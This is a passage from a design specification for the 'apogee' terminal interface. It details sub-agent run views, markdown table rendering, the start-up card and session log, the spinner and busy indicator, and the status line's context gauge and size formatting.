its task's first line, else the generic word) — with its key hint held `bodyIndent` off the right
edge: `esc back · ^x stop` while the run on screen is still running (or still queued for a pooled
worker) and a stop can reach it, and `esc back` alone once it is over or never learned the run id a
stop addresses it by, in the same column the status line's right slot ends in, so the two rows on screen
advertising a key end together — except while the side panel shows: the breadcrumb is a row of the
transcript slot, so its hint then ends at the slot's edge, left of the panel's column, and the two
hints no longer share a column. It is the **one sticky header a view has**: a rooted paint collects
no `❯` block to stick, so the breadcrumb holds the top row for as long as the view is open, and it
is squared out to the full width so the terminal's own background never shows through beside it. It
is painted on the **`surface`** role — the same black field the prompt box's interior and the status
line stand on — and not on the prompt block's gray: the header is a band of apogee's own frame
rather than something the human said, so the view reads as one pane with a band at the top and a
band at the bottom. The header is **four rows**: the band's blank black row, the trail, the band's
second blank black row — all three on the one `surface` field, squared to the full width — and a
blank row beneath the band, unpainted, holding the view's first block off it exactly as the frame's
gap row holds the transcript off the bottom block. The task row beneath it is a padded block like
any sent prompt, and its `▄` half row is added under that spacer rather than standing in for it. The spacer freezes with the band rather than
scrolling away, and it is a click target for nothing. On a screen too short to show the whole
header and a row of the run beneath it, the trail alone is frozen: the band and the spacer are
breathing room, and a header covering every row the view has would leave the reader looking at
nothing. The block cursor's stop on the band is the trail row, the one row of the three that says
where `⏎` goes.
Where the width cannot pay for both, the stop hint first gives way to the plain `esc back` — a key
the view still has — and only then does the hint give way whole rather than truncating — a key hint
nobody can read advertises nothing, and the trail is what the header is for. It gives way for a
second reason too: while a child's ask or approval pane stands inside the view, `esc` answers the
pane and no longer walks up, so the header drops the hint exactly where the status line's right slot
drops it — the two rows advertise one key, and neither may name a press the other does not have. The
trail itself stays, because where the reader is is still true. A motionless click
anywhere on the band — any of its three rows — goes **one** level up, and `esc` does the same: the trail is a sign rather than
a set of jump targets, so leaving a run two deep is two presses. Nor does `esc` walk up while
navigation mode's cursor stands in the side panel: the panel is not the view, so
that press leaves the mode and the view stays open.

**A workflow stage is a level of its own.** A workflow block's stage row (above) opens a **stage
view** when the stage has more than one item, has run more than one round, or has retried its item:
a level of the same stack, under the same four-row header, that lists the stage's items rather than
painting a run. Each item is one delegation-style row — the item's run head, eliding its run, with
the receipt's summary in its outcome slot — which opens that item's run view one level further
down. A stage a repeat re-ran groups its items under `round N` sub-headers, oldest round first, and
an item that was retried shows each earlier attempt as a dim `attempt N` sub-row beneath its row,
which opens that attempt's own run. The trail names the Workflow and the stage:
`← main › audit › fan-out` on the stage view, `← main › audit › fan-out › internal/tui` on an item
opened from it, and — for a stage of one item, which opens its item's run view directly — the stage
crumb ends the trail, since the stage and its run are one thing there. A stage is **not a run**, so
its level is read-only whatever its items are doing: the prompt box reads
`stage <name> · read-only · esc back`, a `⏎` there flashes `stage <name> is not a run — open one of
its items to message it` in the status line's right slot rather than sending, the header offers
`esc back` alone, and the slot states no gauge — a stage fills no window of its own. `^x` on an
item's row under the block cursor stops that item's run, as on any delegation row. A `fan_out`
card has no stage view: its one stage's items are already its rows, and each opens its run view
with the item's name as the crumb.

**`esc` means back, `^x` stops one run, and `esc×2` cancels the Turn.** Two gestures end work and
they reach different things. `^x` **stops one sub-agent's run** and nothing else (ADR 0086 D5):
inside a view it stops the run on screen, and on the block cursor it stops the delegation whose row
the cursor stands on — a member row of a `✦ Sub-agents (N)` umbrella, a nested delegation's row
inside a view, or a sub-agent row in the side panel, each of which takes the key over the view's own
run because that is the run the human is pointing at. It asks for no confirmation, since all it discards is the rest of one delegation's
work: the engine folds what the run had done into the partial result its parent reads, the
parent's Turn goes on, and the row reports `stopped by you` once the run has. On a run that is over,
or one that never learned a run id, `^x` does nothing, and a standing ask or approval pane owns its
keys first. `esc×2` **cancels the whole Turn** — the session's agent and every child running inside
it, since a child cannot outlive the Turn it runs inside — and it belongs to the top level: while a
view is open the status line's right slot reads `esc back · ^x stop` (or `esc back`, once the viewed
run can no longer be stopped, and the short form where the slot cannot hold the long one) where it
would otherwise offer `esc×2 cancel` — unless the viewed run has reported usage, when the slot
states that run's own context gauge instead (never the parent's: "Where it ends", below) — and the
cancel is deliberately not reachable from inside, so a reader one level down cancels the Turn in
three presses, one to walk out and the double-tap there. Each level remembers where the level **below** it was parked, so backing out
lands the reader on the row they opened the run from rather than at the tail of a conversation they
had scrolled up in; a level that was following the tail gets the tail, which is where the
conversation has grown to in the meantime. The view is the display's state and nothing else's: it
is never encoded with the transcript, never written to a session record and never restored, so a
resumed session opens at the top level, and `/clear` forgets it with everything else.

**One activity slot per run, and the row shows the one you are standing in.** Inside a view the
status line's left slot is that run's own slot, verbatim — `scout · reading · 3s` — because the
human is looking at one delegate and the row should say what *that* delegate is doing. At the top
level with delegates running the row is theirs and not the parent's, which has nothing of its own
to report while it waits: exactly one live delegate keeps its own phrase under its own name, and
**two or more are merged into a count** — `2 sub-agents · working` — timed from the oldest live
child's clock, so the number a reader is watching never restarts when a sibling emits. The merged
row says only that delegates are working, because with a fan-out running it cannot honestly say
*what* without picking one of them, which is the flicker the merge exists to end. A **stopping**
top-level slot — the whole-Turn cancel settling — outranks every one of them, whatever view is open.

**The prompt box addresses the child.** In the view of a **running** delegation the box's legend
reads `Message <name>…  ⏎ send · ↑ recall · esc back`, and `⏎` sends that message to that child
rather than to the conversation below: it queues into the child's own mailbox and lands at its next
between-Steps boundary as an ordinary interjection, with the child's tools, mode and confinement
exactly the ones it was spawned with (the glossary's **Interjection**, `capcom know show interjection`; ADR 0063). The parse is the top
level's, so `@file` references and skill `/tokens` ride along as they do anywhere else, while a
`/command` is a word for apogee whatever the box is addressing and never reaches the child. A view
of a run that is **over, or not yet started**, is read-only and says so in the same place —
`<name> has finished · esc back`, `<name> has not started · esc back` — and a message typed into
one is refused with a note at the top level and the draft left standing exactly as it was, to be
carried back up and sent there. While an `ask_user` question or an approval pane stands, the box is
that pane's and says so: it wears the conversation's own legend again for as long as the question
does, because `esc` there cancels the question rather than leaving the view — the child's invitation
comes back the moment the question is away, whether it was answered or died with the Exchange a
cancel or a fault ended. (Since 2026-09-15 — plan 2026-09-14 - 03, item 5 — the question in that sentence
can only be the top-level agent's: `ask_user` is withheld from every child, so a child Run view
sees the ask box take the input only when the session's own agent is asking; a child's approval
pane still does.)

**A staged row names the run it is going to.** A message waiting for a child shows in the
staged-interjection band (below) as `⧖ queued for <name> — <the message>`, because with several
runs live and a view the reader may leave the moment they send, the row is the only thing on screen
that still knows where it is going; a message waiting for the model itself is unlabelled, having
only one place it could go. The name is read at paint rather than captured at staging, so the band,
the breadcrumb and `/usage` cannot come to call the same run different things. The row leaves the
band on the child's own delivery report, whatever that report says: a message that **landed**
becomes the child's own `❯` block inside its run, at the boundary it actually reached, and one that
did not becomes a note at the top level, where the reader finds it on the way out, worded by why it
did not land — `<name> finished before your message landed` (the child completed first),
`<name> was capped before your message landed` (a bound cut the run off),
`<name> was stopped by you before your message landed` (a stop found the child running — the human's
`^x` of that one child, or the cancel of the whole Turn),
`<name> failed before your message landed`,
`<name> was cancelled before your message landed` (the child ended cancelled without a stop finding
it running), or `<name> could not take your message` (the
child refused it at the boundary, or never ran). A reason this build does not know, or a record
written before the reason existed, reads as the first.

---

## Markdown tables in assistant text

**When a table is a table.** A pipe table in an answer renders as a table only once its delimiter
row has landed: a line carrying at least one unescaped `|`, immediately followed by a row built
only from `-`, `:`, spaces and pipes, with at least one `-` per cell and the same cell count as the
line above it. Leading and trailing pipes are optional, `\|` is a literal pipe inside a cell, and
the block ends at the first blank line or the first line with no pipe in it. A delimiter-shaped
line with no header above it is not a table and keeps whatever it renders as today.

**It is ruled, not boxed.** No outer frame and no corners — a table is columns of text separated by
a single **`│` with one space either side** and ruled across by a **`─` under the header and between
every pair of adjacent body rows**, and nothing else, sitting in the same body column the rest of
the answer sits in rather than reading as a boxed object dropped into the transcript. The dividers
and the rules all wear the same muted colour: the frame is not content and must not read as loudly
as the cells it separates. Every cell is padded to the
widest cell in its column. Each cell is
rendered as inline markdown first, so `**bold**` and `` `code` `` inside a cell style the way they
do in a paragraph, and it is that *rendered* width — the painted width, measured by the
width authority like every width in this document — that sets the column, never the source width,
so markup characters and the bytes of a colour escape never push a column open. The **last** column
is padded like every other one, so every line of a table — header, rules and body rows alike — ends
in the same column and the block shows one straight right edge to whatever sits beside it. A row
that stopped at its last word instead would leave a wider gap to the scroll-bar gutter than the
rule above it does, which reads as the bar stepping inward beside the body.

**The header and the rules.** The header row's cells are bold, the same weight `**bold**` earns
anywhere else — and that weight is the only thing setting the header apart, because the line under
it and the lines between the body rows are one and the same stroke. A rule — the delimiter row
renders as the first of them — is a **run of `─` spanning the whole table that crosses every divider
at a `┼`**: the three cells a divider occupies are ruled `─┼─`, so the line reads as one continuous
horizontal rule across the block rather than a dash per column interrupted at every
column division, and each crossing sits in exactly the cell the `│` occupies on the rows above and
below it. Every one of them is exactly one line tall, wears the same muted colour as the dividers,
and — the divider cells being ruled rather than blank — is exactly as wide as every other line of
the block.

**Where the rules go.** One under the header, and one between each pair of **adjacent body rows** —
nowhere else. Never above the first body row, where the header's rule already sits; never below the
last, because there is no bottom frame to close; and never inside a row, because a row whose cell
wraps onto further lines is still one row and its continuation lines stay rule-free, so "more of
this row" never reads as "the next row".

**Alignment is the delimiter row's word.** `:--` left, `--:` right, `:-:` centred, a plain `---`
left; every cell is padded on the side its column names, header cells included. A centred cell with
an odd remainder takes the extra space on its right. A row with fewer cells than the header is
padded out with empty ones and a row with more loses the excess: the column count is the header's
to set.

**The width cap is absolute.** No rendered line ever exceeds the width the block was given, a table
no more than anything else — and it is the **painted** width that is capped, so the cap holds on a
line carrying emoji or CJK on any terminal, not merely in the measure the layout computed with. The
only thing that may cross it is a single grapheme wider than the whole limit, which no break can
divide; it takes a line to itself. Where the natural column widths plus the dividers between them do
not fit, the widest column is shrunk one cell at a time — the leftmost of them where two are equally
wide, so the outcome is the same every repaint — until the table fits, and a cell too wide for the
column it lands in **wraps** inside that column. Nothing is cut: there is no `…` anywhere in the
table contract, and the single indivisible grapheme above is its one exemption. No column is ever
shrunk below **four cells** of content: narrower than that a wrapped cell comes apart into a letter
or two per line, which reads as vertical text with a rule beside it rather than as a column. That
minimum is a floor on the shrink, not a width every column is handed — a column whose content is
naturally narrower keeps its own width and is never charged the four cells it would not have used.
If the width cannot give every column that readable minimum once the dividers between them are paid
for, the block is not drawn as a table at all: it falls back to the plain paragraphs it would have
been before, which is always readable and never overflows.

**One row is as many lines as its tallest cell.** A cell too wide for its column wraps inside it,
and the row becomes as many physical lines as the tallest of its cells needs — undivided by a rule,
which goes between rows and never inside one. Cells are
**top-aligned**: a shorter cell's content sits on the row's first lines and its blank lines fall
below it, never above. The height is **unbounded** and nothing is ever dropped — a cap would only
put the cut back at a different threshold. Every line of the block is still exactly the table's
width, the continuation lines of a wrapped cell and the blank filler beside it included, so the
straight right edge above holds through a wrapped row as it does through the rules.

**A partial table is plain text.** While a table streams in, everything before the delimiter row is
ordinary paragraphs — the contract every other half-typed construct keeps — and the block snaps
into a table on the row that completes it. Columns go on measuring themselves against the rows that
have arrived, so a table may widen a column as it streams; that reflow is expected and costs
nothing but a repaint.

**Before and after.** What the model emits:

```
| Tool | Calls | Notes |
|:--|--:|:-:|
| Read File | 12 | fast |
| Run | 3 | `go test ./...` |
```

and what the transcript draws for it at 34 columns of body width — `Tool` left, `Calls` right,
`Notes` centred, the header bold, `go test ./...` styled as inline code with its backticks gone:

```
Tool      │ Calls │     Notes
──────────┼───────┼──────────────
Read File │    12 │     fast
──────────┼───────┼──────────────
Run       │     3 │ go test ./...
```

Two of those five lines carry trailing blanks out to the rule's last column — the padding of the
centred `Notes` column, which print cannot show. All five are 33 columns wide: the three columns
are 9, 5 and 13 cells wide and each of the two dividers costs three more. The two body rows are
ruled apart by the same stroke that underlines the header, and neither the top nor the bottom of the
block is closed.

---

## The start-up box

**What it is, and where it sits.** The first entry of every transcript is a one-time card: the
block-art `APOGEE` wordmark with the session's facts beside or under it.

```
╭──────────────────────────────────────────────────────────────────────────────╮
│ ▗▄▄ ▄▄▄ ▗▄▄ ▗▄▄▖▗▄▄ ▗▄▄                          host     workstation        │
│ ▗▄▄▌▌  ▌▌  ▌▌  ▌▙▄▄▌▙▄▄▌                         model    qwen3.6-27B-Q4_K_S │
│ ▚▄▄▌▙▄▄▘▚▄▄▘▚▄▄▌▚▄▄ ▚▄▄                          context  32k                │
│     ▌        ▄▄▘                                 version  v0.25.0            │
╰──────────────────────────────────────────────────────────────────────────────╯
```

It is a transcript entry like any other — it scrolls away with the scrollback — and it is laid out
at the transcript's content width, so its right border lands on the column every other entry's
content ends at, and it reflows on every repaint. Its frame is the prompt box's rounded `╭ ╮ ╰ ╯` in
the same chrome tone with one column of padding inside, but with **no fill**: where the input box and
the pop-up panes sit on solid black, the card is transparent. The wordmark is painted plain. The card
is never written into a session record: `/clear` and a `/sessions` resume each empty the transcript
and seed a fresh card at its top, and a resumed scrollback is replayed under one.

**The rows.** Up to four label/value pairs — `host`, the server's alias or, without one, its
endpoint; `model`, the bound model id with its directory and a weight-file extension (`.gguf`,
`.ggml`, `.bin`, `.safetensors`) stripped, as the footer shows it; `context`, the window in the one
size spelling ("How a size is spelled", under the status line's right slot); `version`, the clean
release version rather than the provenance-tagged one the footer carries. The label is muted and
padded to the widest label's column, then two spaces, then the value in the plain text colour. Host
and model come from config, the CLI or the server, and are escape-stripped.

**Two layouts, chosen by width.** The **wide** card is drawn whenever the room inside the border and
its padding holds the wordmark, a gap of at least four columns and the info block: the wordmark on
the left, the info block right-aligned so its widest row sits flush against the right padding and
the shorter rows, left-aligned within the block, trail off toward it. Wordmark line *i* pairs with
info row *i*, top-aligned, with no spacer row, and a fact with no value — an unknown context window,
a model not bound yet — drops its row. Otherwise the **stacked** card is drawn: the wordmark, one
blank line, then `host`, `model` and `version` beneath it, with no `context` row and all three
present even when a value is empty. A stacked row too long for the card ends in `…` rather than being
cut silently at the border — a port one digit short must not read as a fact — and is never wrapped
onto a second line, since a host, a model and a version are single tokens a wrap would only cut one
line lower. The wordmark is left to the border: block art has no tail to elide, and it overruns
only far below the widths where the rows do.

**Restated in place, never added twice.** The facts are frozen when the card is seeded, and when
they change the same entry is restated where it already sits in the scrollback: a model the
heartbeat binds late on a cold start (until then the card has no model to name), a heartbeat
rebind, a `/server` switch, a server bound from the pre-bound ask, and the update check's answer
below. A transcript with no card yet is left alone.

**The version row names the upgrade (ADR 0097).** The interactive TUI asks once per launch, off the
Update loop from `Init`, whether a newer release is published; the first frame never waits for the
answer, so the card first paints the version alone. When the answer names a newer release the version
value is restated as `<current> → <latest> · <command>` — `v0.24.11 → v0.25.0 · brew upgrade apogee`
— where the command is the upgrade command for the way this binary was installed. It is the row's
one value in the value's own plain colour: no style of its own, no extra row, no transcript note.
Once found it holds for the whole launch, since every later card — re-seeded by `/clear` or a
`/sessions` resume, restated by a rebind, a server switch or a bind — composes the version from the
same answer.
With nothing to say — no newer release, offline, any failure, `update-check: false`,
`APOGEE_NO_UPDATE_CHECK`, a `dev` or `.dirty` build, an install whose upgrade command cannot be told,
or any Driver but the TUI — the row is byte-identical to a card with no check at all. Were a host
to answer with no command, the value would read `<current> → <latest>` with no `·` segment; the
binary's own host never does, it answers nothing instead. With no current version there is nothing to point
an arrow from, and the value stays as it is. The longer value widens the info block, so it can tip a
card that was wide into the stacked layout — which drops the `context` row — and on a stacked card
too narrow for it the row ends in `…` like any other.

**The session log beneath it (2026-11-12).** The routine notes a session starts with — the context
files it loaded, Auto's disclosed residuals, model facts such as mandatory reasoning, the first
heartbeat's rebind notes (model profile, roster change, a hint), the note explaining the footer's
`git refused` marker (a git refusal is routine) — do not each take a line. They
gather into ONE transcript block that sits below the card, and below any scrollback a resume
replays under it, collapsed by default to its counted header in the Tasks card's grammar:

```
╭──────────────────────────────────────────────────────────────────────────────╮
│ ▗▄▄ ▄▄▄ ▗▄▄ ▗▄▄▖▗▄▄ ▗▄▄                          host     workstation        │
│ …                                                                            │
╰──────────────────────────────────────────────────────────────────────────────╯
✦ Session log (4 notes) ▶
```

Opened — a click on it, or `alt+up` into navigation mode and `enter` on it — the header's `▶` turns
`▼` and every note is its own `· <text>` row beneath it, uncapped, in the tone an expanded block's
body wears. A note is one paragraph: any line break it was worded with folds to one space as it
joins the log, and a note too long for the window soft-wraps, hung at its text column:

```
✦ Session log (4 notes) ▼
  · <note>
  · <a note too long for one row, soft-wrapped at the window's width and
    hung at its text column>
  · <note>
  · <note>
```

The header reads `(1 note)` for one. The fold is the log's own — per-block, session-only, never
`ui.task-list-open` ("Collapsed and expanded blocks", above). **A notice that needs the human is
never folded away:** Auto running unconfined, degraded Auto, a skipped MCP server, an MCP server's
tool list cut short, a group-readable config under `sessions.share-group`, an unreadable context
file, standing content over its Budget share, a colour-scheme warning, a refused rebind, a profile
roster that was not applied, an unknown context window, an effort level the new model dropped, the
server going offline or coming back, a routing notice, a server fallback the display could not
follow, and a choice that could not be saved to config.yaml each keep their own `· …` note line
outside the log, exactly as before. These loud kinds, and the routine ones, are defined once, in
`internal/tui/noticekind.go` (`noticeKinds`); a drift test fails when a loud kind is missing from
this list. The log holds routine notes only, so a start with none paints no log at all — never an
empty `(0 notes)` header.

**One log per session, open until the first Exchange.** Each session boundary — launch, `/clear`,
`/new`, a `/sessions` restore — opens a fresh log, and it absorbs routine notes until the
session's first Exchange launch (`Model.enterRunning`: a submitted prompt, `/continue`, a workflow
wake, `/compact`); a note that arrives after that prints as its own line, as it always has, and the
log's count stops where it stood. The log is ephemeral like the card: never written into a session
record, re-derived at each start. Only the TUI's transcript changes: what apogee prints on stderr
at launch, and every `apogee headless` and `apogee daemon` line, stay byte-for-byte as they were.

---

## The status line's spinner

**Which animation.** The two braille cells opening the running status line above are the `snake`
style, the default: six dots walking the outer ring of the 4×4 dot grid two cells form side by
side, one lap a second. `ui.spinner` in `config.yaml` selects the animation — `snake`, `glitter`
(a pair of cells re-rolled twenty times a second out of the braille block sorted by density,
under a six-second swell to a solid `⣿⣿` and back), or `classic`, the single-cell `⣾⣽⣻⢿⡿⣟⣯⣷`
rotation apogee shipped before and still supports. Only `classic` is one column wide; the other
two are two, which shifts the activity phrase one column right of the sketch's older single-cell
`⣻`. The phrase and the elapsed clock beside it are the same for every style.

**Which colour.** `ui.spinner-color` runs a soft ten-second loop through the active scheme's four
`spinner-*` roles, visited in order and closing back on the first (violet → green → amber → pink
under `dark`), over whichever style is selected; with it off, the glyph keeps the terminal's own
text colour on the status bar's field. Picking another colour scheme moves the loop with it — the
stops are the scheme's, not this file's. The two keys are
independent — every style renders both coloured and plain — so picking `classic` does not turn
the loop off, and `classic` with the loop off is exactly the status line apogee rendered before
the styles existed. The loop is quantised downstream by the terminal, so on a 256-colour
terminal it steps visibly and on a 16-colour one it collapses to a couple of tones; that is what
turning it off is for.

**Outside a Turn: the busy indicator.** The spinner is not the running row's alone. An idle session
can still be waiting on something slow, and on a slow box such a wait runs for a minute or more,
where a word that never moves reads as a frozen screen. So while the session is idle and waiting, the
status line carries the wait in the running row's shape — `⠶⠶ loading qwen3… · 01:04s`: the glyph in
the selected `ui.spinner` style under the `ui.spinner-color` loop, the wait's word, and a clock
counting from when the wait began. The word is the one apogee already shows for that wait, and the
waits rank most specific first: a launcher verb in flight (`loading <profile>…`, `unload-model…`,
`stop-server…` — the footer's model slot keeps its own word beside it, unchanged), a footer git
action (`git pull…`, `git push…`, `git sync…` and the rest — the note its start writes; the branch
listing that opens switch branch is not one, since it switches nothing and lands in a moment), a
`/sessions` record load (`loading session…`), a bare `/rename`'s naming call (`naming this
session…`), a wired heartbeat that has not bound a model yet (`connecting…` — never on an
offline session, nor on one whose server has answered that it is still loading its model (the
footer's `loading` says that), nor on one that started with no server bound, since none of them
has a beat coming soon to end it), and an MCP server's dial running off the loop after a live config change
(`reconnecting MCP…` — one word however many servers are dialling, ranked below `connecting…`
because the dials change only which tools the next Turn sees). One shows at a time, the highest
ranked, and a wait whose word changes — a load handing over to `connecting…` — is a new wait whose
clock starts again. The busy form carries no `· quiet` qualifier, no throughput and no Exchange
total: those speak for an Exchange's stream, and a wait has none. It is the third of the facts an idle frame may carry (below), and the other two
outrank it. A pop-up still reading what it lists — the `/sessions` browser before its listing, the
`/workflows` item view before its item — is a wait too, but one its own `loading…` row narrates with
the same turning glyph (see the `/sessions` pop-up), so the status line stays blank for it. When the
wait ends the slot is as it was. The tick that turns an idle busy glyph never flips a live star:
stars blink only while a Turn runs (the live star, above).

**When the phrase says nothing is happening.** A spinner keeps turning whether or not the engine is
still answering, so a running phrase gains a qualifier once the engine has gone silent: the
`thinking · 21:03s` of a moment ago reads `thinking · quiet · 21:03s`, with the inserted `· quiet`
in the scheme's amber `warning` role. The row keeps ONE clock, and it is the activity's: in the case
this was built for nothing arrived after the request went out, so the silence and the phrase are the
same span and a second duration behind the word would state that one fact twice — and the clock
never jumps backwards when the word appears or clears. `ui.stall-after` is the threshold the silence
has to cross — `120s` by default, `0` turns it off — and what it measures is the time since the last
engine event of any kind arrived, so the word appears by itself and disappears by itself the moment
one does. It is a fact and not a verdict: a large prompt is legitimately silent for a minute or two,
so the row reports the silence and says nothing about what it means. Only `thinking` and
`responding` carry it — a silent tool call is the tool taking its time, and a stop already says what
it is doing — and the states waiting on a human (an open question, an approval) never do, the
silence there being the human's own. When the row is tight it is the second thing the left slot
gives up, after the Exchange total (below), dropped whole rather than truncated.

**How fast it is generating.** While a Turn runs, the phrase ends in a `· N tok/s` readout in the
status bar's own colour — `⣻ responding · 12s · 38 tok/s` (`throughputSuffix`). N is the last
completion's server-reported completion-token count over the window from that Turn's first output
event, reasoning or visible token, to the usage report that closes it, rounded to a whole number;
it stands until the next completion replaces it. Below one token per second it renders nothing, and
so does an unmeasured completion — a window shorter than a quarter of a second reads as no reading
at all rather than a clamped or invented number — so the row never shows `0 tok/s`. The readout is
part of the phrase, not a slot of its own: the states waiting on a human, the error and idle never
carry it, and a row too tight for the whole phrase truncates it from the right with the rest.

**How long the whole Exchange has run.** The activity's clock restarts every time the work changes
— a new tool call, the reply starting to stream, a delegate taking the row — so beside it the
running row carries a second, steadier reading: the Exchange's total, `[total 03:15s]`, in the
status bar's own colour, ahead of the throughput readout — `⣻ responding · 12s [total 03:15s] · 38
tok/s` (`totalSuffix`). It counts from the moment the human's message went out, read off the
top-level run's own clock and never the shown slot's, so it keeps counting across every change of
activity, a delegate fan-out and an open run view alike, and it rides the spinner's tick rather
than a timer of its own. Only the running state carries it; idle, the states waiting on a human and
the error read exactly as they did without it. It is the first thing the row gives up: on a tight
row the left slot drops the total whole before the quiet qualifier and before the phrase is
trimmed, and it gives way to every hint in the right slot — the primed `ctrl+c` and `esc` hints, a
flash, `esc×2 cancel`, a run view's `esc back · ^x stop` — so a hint that would stand whole beside
the plain phrase is never dropped or shortened to keep it. In Watch mode both clocks are the
watched session's own: the total counts from the watched prompt's journal line and the phrase clock
from the line that set the phrase, read only as distances between the journal's own stamps, so the
two machines' clocks being set differently skews neither; right after attaching to a quiet session
both can run a little behind the owner's. The throughput readout and the `quiet` qualifier are the
watched run's on the same terms: the tok/s window runs from that Turn's first output line to the
usage line that closes it, and the silence the qualifier measures counts from the journal line that
last restamped it, both read off the journal's own stamps rather than off when the lines reached
you, so a burst folded at once is not read as a fast run and a journal that went silent minutes ago
reads `quiet` at once.

---

## The status line's right slot

**Where it ends.** The right end of the status line is one slot that its occupants take in turn —
the context-usage gauge (`16k/32k 50% █████░░░░░` in the sketch above — the tokens used out of the
window they are measured against, because a fill only means something beside the limit it fills,
and where `░` draws the empty half of the ten-cell track: on screen those cells are a painted
dark-gray field carrying no glyph of their own), the key hint that stands in for it while there is
no fill to state (`esc×2 cancel` while a turn runs with nothing measured or estimated yet,
`esc back · ^x stop` while a run view is open on a run that can still be stopped and has reported
no usage yet — falling back to `esc back` where the slot cannot hold it — and
`esc back` alone once that run is over,
`enter dismiss` after an error, the
primed-`ctrl+c` and armed-`esc` lines), and
the mouse-copy flash. The gauge is the fill of the run the reader is looking at: at the top level the
session's own agent, in a read-only watch the watched run's — lit as the watch opens and measured
against the window the watched run is bound to, as its journal's opening frame names it (a journal
from an older apogee, or a frame naming no window, e.g. after a `/server` move, uses your own window
until the run's first reading names its own), with `/usage` agreeing and `esc` back restoring your
own — inside a run view the viewed run's — its latest reading against the window that
run filled — and never the parent's there, since a parent's fill above a child's transcript is a
number about someone else; a stage view lists runs and fills no window, so it states none. At the
top level the gauge does not wait for the server: until the first usage reading lands — again after
`/clear` or `/compact` zeroes it, and all session long on a server that reports none — it states the
engine's own estimate of the next request instead, taken at each Turn start and spelled the same way
with a `~` in front (`~9k/32k 28%` and its track), so a long first Turn (a Recipe's whole Workflow
runs before the model's first request) shows a fill rather than a hint. Between readings the gauge
moves too: each time a tool result lands in the top-level conversation the engine estimates the
grown fill, and the gauge shows that `~` figure over the last reading until the next reply's usage
reading measures it again (a compaction's maintenance reading does not); a watch follows the
journal's `context_estimate` lines the same way. Inside a run view a tool result in the viewed run
moves its gauge the same way, to that run's `~` estimate against the same window, until the run's
next usage reading — but only once the run has reported a reading at all: before its first reading
the slot keeps `esc back`, and the run's own block in the transcript keeps stating its last
reading. The estimate takes the slot
from `esc×2 cancel` exactly as a reading does, and never from `enter dismiss`; with neither a reading
nor an estimate the slot falls through to its hint. The armed-`esc` line reads `press esc again to cancel`, and while a pooled
sub-agent group is in flight in the open Turn it says what the second press would do: `press esc
again to cancel — keeps 3 finished delegations, stops the rest` where members have already
reported (`1 finished delegation` for one), or `press esc again to cancel — ctrl+g a message instead
skips the 5 queued` where none has and members are still queued behind the cap. Either long form is
composed only where the row has room for the whole sentence — a row too tight for it falls back to
the plain line, never to a clipped one — and a delegation the engine settled before it started (its
result opens `sub-agent not started:`) counts as neither finished nor queued. Whichever one is showing, it
ends **two columns short of the window edge** (`bodyIndent`) — the mirror of the two columns the
left slot leads with, and the same column the footer's mode marker below it ends in, so the
gauge's last track cell in the sketch sits directly above the last character of `ask before`. The
margin belongs to the slot, not to any one occupant: the gauge and every hint end in that column,
and nothing in the slot ever touches the edge. The black field runs past it to the edge
regardless — the row is one unbroken band, as it is on the left. In a window too narrow to hold
both slots the right one is dropped whole rather than squeezed, two columns sooner than it used
to be. The **gauge** is the one occupant the left slot makes room for: while it holds the slot the
left one is composed to the window less the gauge, its margin and a one-column gap, so a long
phrase — a delegate named by a long item label — is trimmed to leave the gauge standing rather than
pushing it off the row. The room comes out of the phrase alone; the gauge is dropped as before only
where the lead and the trail after the phrase (the queued count and the workflows' readout, whole)
cannot stand beside it. The hints get no such reservation and keep the drop rule.

**How a size is spelled.** Every context size on screen goes through one formatter — both halves
of the gauge, the sub-agent block's middle cell, the startup box's window, the rebind and
heartbeat notes, the `— 32k` gloss in the pickers — so the whole frame states a window in one
language rather than each site inventing its own. It counts in **binary steps of 1024** and wears
the plain suffixes `k`, `M`, `G`, because the windows themselves are powers of two and the models
are named for them: `32768` reads `32k` and `131072` reads `128k`, which is what the reader was
told they bought. The accepted price of the binary step is that a decimal round number does not
stay round — `128000` reads `125k`. The unit is then chosen so that **the displayed number never
reaches a thousand**: it steps up rather than running on, so `999k` is the largest thing `k` ever
spells and a million-token window reads `1M`, never `1024k`. `k` is always a whole number (`2k`,
`32k`, `977k`); `M` and `G` carry one decimal only while it says something (`1.1M`, against `1M`
and `15M`); anything under a thousand is just itself (`999`). A size that is **not known** is
spelled as nothing at all — the empty string is the sentinel, which is why a cell or a row with no
reading behind it disappears instead of painting a `0`. One reading wants finer grain and gets one
decimal in every unit (`~4.1k`, `~32.0k`): the standing-content note that fires when the system
prompt and the context files overrun their Budget share, where a measured count is set against a
limit the coarse form would round it onto. File sizes are a different domain and keep their own
`KiB`/`MiB`.

**And what the left slot sheds.** The left slot carries the state's own words — the running phrase
and its clock, `approval needed`, `answer needed`, `error` — and after them the `N queued` count of
what is waiting to go out. It is composed **to** the window's width, in the order it is read for,
exactly as a pane's title row is: the **count** is the last thing it gives up and the **phrase** is
what is trimmed around it (`⣾ read… · 5 queued` at 20 columns), because on the short windows where
the band has been dropped that count is the only thing the whole frame says about the queue. Below
two columns of room the phrase goes whole, separator and all, rather than reading as an ellipsis.
While a message staged with `⏎` waits out a sub-agent group's members still queued behind the cap
(a pooled group's queued members have rows; a serial group's, not drawn yet, are counted off the
size the engine announces for the group), the count carries when it lands and how to send it sooner — `1 queued · after the wave · ctrl+g sends now` — and is kept whole the same way;
a message sent with `ctrl+g` skips those members, so the count says nothing more (ADR 0025, amended
2026-10-05).
While the context gauge holds the right slot the width the slot is composed to is the window less
the gauge's room, so the phrase is also what gives way to the gauge — never the count, and never an
idle or trail-only slot, beside which the gauge is dropped instead.
The trimming is now the rare case rather than the ordinary one: a running phrase is a **verb and a
clock** (`reading · 3s`) since the tool's target left this slot, so on any window with room for the
gauge it arrives whole — which is the point of it having left. The order above is what happens on
the windows narrow enough that something must still give.

**And the background workflows' readout.** After the count, in every state, the slot says how many
background workflows run — `1 workflow running`, `2 workflows running` — and, while one of them waits
on the human for an approval or an `ask` stage's answer, `· 1 workflow waiting for you`
(`N workflows waiting for you`). It is folded from the workflows' own phase events, never read off
the engine, and it keeps the count's rule: whole or not at all. The waiting prompt itself opens in
the approval or the answer pane as soon as the session is idle and no modal pane is up — a question
under a `background workflow <name> asks:` line — and closes back to idle when answered; `esc` sends
it back to wait, still counted, until the next exchange's end offers it again or the human opens
it from `/workflows`. That pane's list reads `waiting for you` as such a workflow's state, and its
detail's hint adds `^a answer`: `^a` closes the pane and opens the workflow's oldest waiting prompt,
a dismissed one included, through the same route — at idle only; mid-turn it notes
`a question opens only while the agent is idle — press ^a again once it is` and opens nothing.
